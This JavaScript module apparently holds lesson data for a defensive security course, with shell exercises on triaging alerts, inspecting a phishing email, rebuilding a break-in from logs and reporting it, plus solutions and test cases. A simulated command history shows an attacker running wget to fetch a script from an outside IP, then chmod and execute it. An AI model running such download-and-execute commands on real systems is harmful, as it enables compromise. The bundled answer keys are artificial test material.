(function (CR) {
'use strict';
const tipos = { e: 'explica', p: 'predice', a: 'arregla', r: 'reto', s: 'resumen' };
function ficha([tipo, titulo, texto, codigo, dato, salida, extra]) {
  const paso = { tipo: tipos[tipo], titulo, texto: [texto], codigo, idioma: 'en' };
  if (tipo === 'a' || tipo === 'r') {
    Object.assign(paso, extra, { solucion: dato, salidaEsperada: salida, objetivo: texto,
      pistas: [tipo === 'a' ? 'Run the example and check where it fails.' : 'Go step by step: filter the lines first and look at what comes out.'] });
  } else if (tipo === 'p') {
    const posicion = (titulo.length % 3);
    const opciones = dato.slice();
    [opciones[0], opciones[posicion]] = [opciones[posicion], opciones[0]];
    Object.assign(paso, salida, { pregunta: 'What will happen when you run the script?', opciones, correcta: posicion, explicacion: texto });
  } else Object.assign(paso, dato);
  return paso;
}
const alerts = { fs: { 'alerts.log': '09:01 LOW 10.0.0.4 port-scan\n09:03 HIGH 203.0.113.9 brute-force\n09:10 MEDIUM 10.0.0.7 large-download\n09:12 HIGH 203.0.113.9 root-access\n09:20 LOW 10.0.0.4 ping\n09:31 HIGH 10.0.0.7 malicious-file\n' } };
const few = { 'alerts.log': '10:00 LOW 10.0.0.2 ping\n10:05 HIGH 198.51.100.4 brute-force\n10:09 MEDIUM 10.0.0.2 large-download\n' };
const mail = { fs: { 'mail.eml': 'From: Safe Bank <support@safe-bank.example.net>\nReply-To: billing@prizes.example.org\nTo: ana@beacon.local\nSubject: URGENT: your account closes today\nReceived: from 198.51.100.23\nAuthentication-Results: spf=fail dkim=fail\n\nHi Ana, sign in now or you will lose your account:\nhttp://safe-bank.example.net.access.example.org/login\n' } };
const message = spf => 'Received: from 198.51.100.23\nAuthentication-Results: spf=' + spf + '\n';
const mailbox = { 'invoice.eml': message('fail'), 'meeting.eml': message('pass'), 'prize.eml': message('fail') };
const otherMailbox = { 'notice.eml': message('pass'), 'password.eml': message('fail') };
const suspects = 'for f in *.eml; do\n  if grep spf=fail "$f" > /dev/null; then\n    echo "$f"\n  fi\ndone';
const logins = '02:10 FAIL root 203.0.113.9\n02:11 FAIL root 203.0.113.9\n02:12 FAIL admin 203.0.113.9\n02:13 OK admin 203.0.113.9\n08:00 OK ana 10.0.0.4\n';
const otherLogins = '04:00 FAIL root 203.0.113.9\n04:30 OK root 203.0.113.9\n05:00 OK ana 10.0.0.4\n';
const thirdAttack = '04:00 FAIL root 198.51.100.7\n04:01 FAIL root 198.51.100.7\n04:30 OK root 198.51.100.7\n05:00 OK ana 10.0.0.4\n';
const history = '02:14 admin wget http://203.0.113.9/m.sh\n02:15 admin chmod +x m.sh\n02:16 admin ./m.sh\n08:05 ana ls\n';
const trail = { fs: { 'auth.log': logins, 'history.log': history } };
const fingerprint = '9c8156bf2b8bd08f607dcf0bffe052c283cdc33831e21456cfc9c91c0d625600\n';
const integrity = 'current=$(sha256sum config.txt | cut -d\' \' -f1)\noriginal=$(cat original.sha256)\nif [ "$current" = "$original" ]; then\n  echo INTACT\nelse\n  echo MODIFIED\nfi';
const escalate = 'n=$(grep -c HIGH alerts.log)\nif [ "$n" -ge 3 ]; then\n  echo ESCALATE\nelse\n  echo WATCH\nfi';
const report = 'ip=$(grep FAIL auth.log | cut -d\' \' -f4 | sort -u)\nwhen=$(grep OK auth.log | grep "$ip" | cut -d\' \' -f1)\necho "IP: $ip"\necho "Time: $when"\necho "Failures: $(grep -c FAIL auth.log)"';
const processes = { procesos: [{ pid: 418, user: 'apprentice', cpu: 0.1, mem: 0.3, command: 'bash' }, { pid: 733, user: 'admin', cpu: 91.0, mem: 4.2, command: './m.sh' }] };
const datos = [
  ["Alert triage", [
    ["e","The alert queue","A SOC is the team that watches a network and responds to attacks. Your shift starts with this queue: each line has a time, a severity, an IP and what happened.","cat alerts.log",alerts],
    ["e","Serious ones first","You cannot look at everything at once. Start with the HIGH severity alerts.","grep HIGH alerts.log",alerts],
    ["e","The shift summary","Keep the severity field, sort it and count how many there are of each one.","cut -d' ' -f2 alerts.log | sort | uniq -c",alerts],
    ["p","Count without showing","With -c, grep does not show the lines: it only says how many match.","grep -c HIGH alerts.log",["Just the number 3","The three HIGH lines","The number 6, which is every line"],alerts],
    ["r","IPs behind the serious alerts","Show the IPs that caused HIGH alerts, sorted and without repeats.","grep HIGH alerts.log","grep HIGH alerts.log | cut -d' ' -f3 | sort -u","10.0.0.7\n203.0.113.9\n",{...alerts,"casos":[{"fs":few,"salida":"198.51.100.4\n"}]}],
    ["r","Should you escalate?","Print ESCALATE if there are 3 or more HIGH alerts, and WATCH if there are fewer.","echo WATCH",escalate,"ESCALATE\n",{...alerts,"requiere":["sustitucion","if"],"casos":[{"fs":few,"salida":"WATCH\n"}]}],
    ["s","Triage cheat sheet","Sort by severity, group by IP and escalate whatever you cannot explain.","grep HIGH alerts.log\ngrep -c HIGH alerts.log\ncut -d' ' -f2 alerts.log | sort | uniq -c\nsort -u",alerts]
  ]],
  ["The suspicious email", [
    ["e","Read it without touching it","Ana forwarded this email. Opening it as text is safe: you see everything inside without clicking any link.","cat mail.eml",mail],
    ["e","Who it claims to be","From is the sender you see. Reply-To is where your answer would go. If they have nothing to do with each other, that is a bad sign.","grep -E \"^(From|Reply-To):\" mail.eml",mail],
    ["e","Proof of origin","SPF and DKIM check that the email really comes from who it says. fail means that check did not pass.","grep Authentication-Results mail.eml",mail],
    ["p","Where does the link go?","The real domain is the end part: example.org. Everything before it only imitates the bank name.","grep http mail.eml | cut -d/ -f3",["safe-bank.example.net.access.example.org","safe-bank.example.net","login"],mail],
    ["r","The IP that sent it","Show only the IP address from the line that starts with Received:.","grep Received mail.eml","grep \"^Received:\" mail.eml | cut -d' ' -f3","198.51.100.23\n",{...mail,"casos":[{"fs":{"mail.eml":"Received: from 203.0.113.50\n"},"salida":"203.0.113.50\n"}]}],
    ["r","Check the whole mailbox","Show the name of every .eml file that has spf=fail.","ls",suspects,"invoice.eml\nprize.eml\n",{"fs":mailbox,"requiere":["for","if"],"casos":[{"fs":otherMailbox,"salida":"password.eml\n"}]}],
    ["s","Anti-phishing cheat sheet","Urgency, an odd sender, spf=fail and a link that is not what it seems. If you see it: do not click, report it and block the sender.","cat mail.eml\ngrep -E \"^(From|Reply-To):\" mail.eml\ngrep spf= mail.eml\ngrep http mail.eml",mail]
  ]],
  ["Rebuilding the attack", [
    ["e","Someone got in overnight","auth.log keeps the login attempts. Look at which ones worked and at what time.","grep OK auth.log",trail],
    ["e","Everything that IP did","Filter by the odd IP: three failures in a row and then a success. It guessed the password.","grep 203.0.113.9 auth.log",trail],
    ["e","The timeline","sort can join several files. Since every line starts with the time, the result tells the story in order.","sort auth.log history.log",trail],
    ["p","After getting in","With the admin account they downloaded a program, made it executable and ran it: three commands.","grep admin history.log | wc -l",["3","1","4"],trail],
    ["r","Time of the break-in","Show only the time at which IP 203.0.113.9 managed to get in.","grep 203.0.113.9 auth.log","grep OK auth.log | grep 203.0.113.9 | cut -d' ' -f1","02:13\n",{...trail,"casos":[{"fs":{"auth.log":otherLogins},"salida":"04:30\n"}]}],
    ["r","Was the config changed?","original.sha256 holds the fingerprint of config.txt from when it was fine. Print INTACT if the current fingerprint matches and MODIFIED if it does not.","sha256sum config.txt",integrity,"MODIFIED\n",{"fs":{"config.txt":"port=22\nroot_login=yes\n","original.sha256":fingerprint},"requiere":["sustitucion","if"],"casos":[{"fs":{"config.txt":"port=22\nroot_login=no\n","original.sha256":fingerprint},"salida":"INTACT\n"}]}],
    ["s","Investigation cheat sheet","Find the first login that worked, follow what came next and check which files changed.","grep OK auth.log\ngrep IP auth.log\nsort auth.log history.log\nsha256sum config.txt",trail]
  ]],
  ["Incident report", [
    ["e","Save the evidence first","The attacker's program, m.sh, is still running. Save the process list before asking an administrator to stop it: if it is stopped first, the evidence is lost.","ps aux > evidence.txt\ngrep m.sh evidence.txt",processes],
    ["r","Write the report","Take everything from auth.log and print three lines: \"IP: \" with the IP that failed to log in, \"Time: \" with when it succeeded and \"Failures: \" with how many attempts failed.","echo \"IP: \"",report,"IP: 203.0.113.9\nTime: 02:13\nFailures: 3\n",{...trail,"requiere":["sustitucion"],"casos":[{"fs":{"auth.log":thirdAttack},"salida":"IP: 198.51.100.7\nTime: 04:30\nFailures: 2\n"}]}],
    ["s","Incident response cheat sheet","The order matters: detect, save evidence, contain, clean up, recover and write down what you learned.","1. Detect the alert\n2. Save the evidence\n3. Contain: block the IP and the account\n4. Clean up: remove what was left behind\n5. Recover and change passwords\n6. Write the report",{}]
  ]]
];
const frases = [
  'Sort the alert queue and decide which one to handle first.',
  'Investigate a suspicious email without clicking anything.',
  'Follow the traces in the logs and build the timeline.',
  'Save the evidence and explain what happened clearly.'
];
function temaSocCiber(titulo, pasos, indice) {
  const proyecto = indice === frases.length - 1;
  const necesita = proyecto ? 'All of the previous topics.' :
    indice === 0 ? 'No previous step.' : datos[indice - 1][0] + '.';
  return { titulo, frase: frases[indice], necesita, proyecto, pasos: pasos.map(ficha) };
}
const temas = datos.map(([titulo, pasos], indice) => temaSocCiber(titulo, pasos, indice));
if (typeof module !== 'undefined') module.exports = temas;
else CR.Idioma.registrar('en', 'socciber', temas);
})(globalThis.CR);
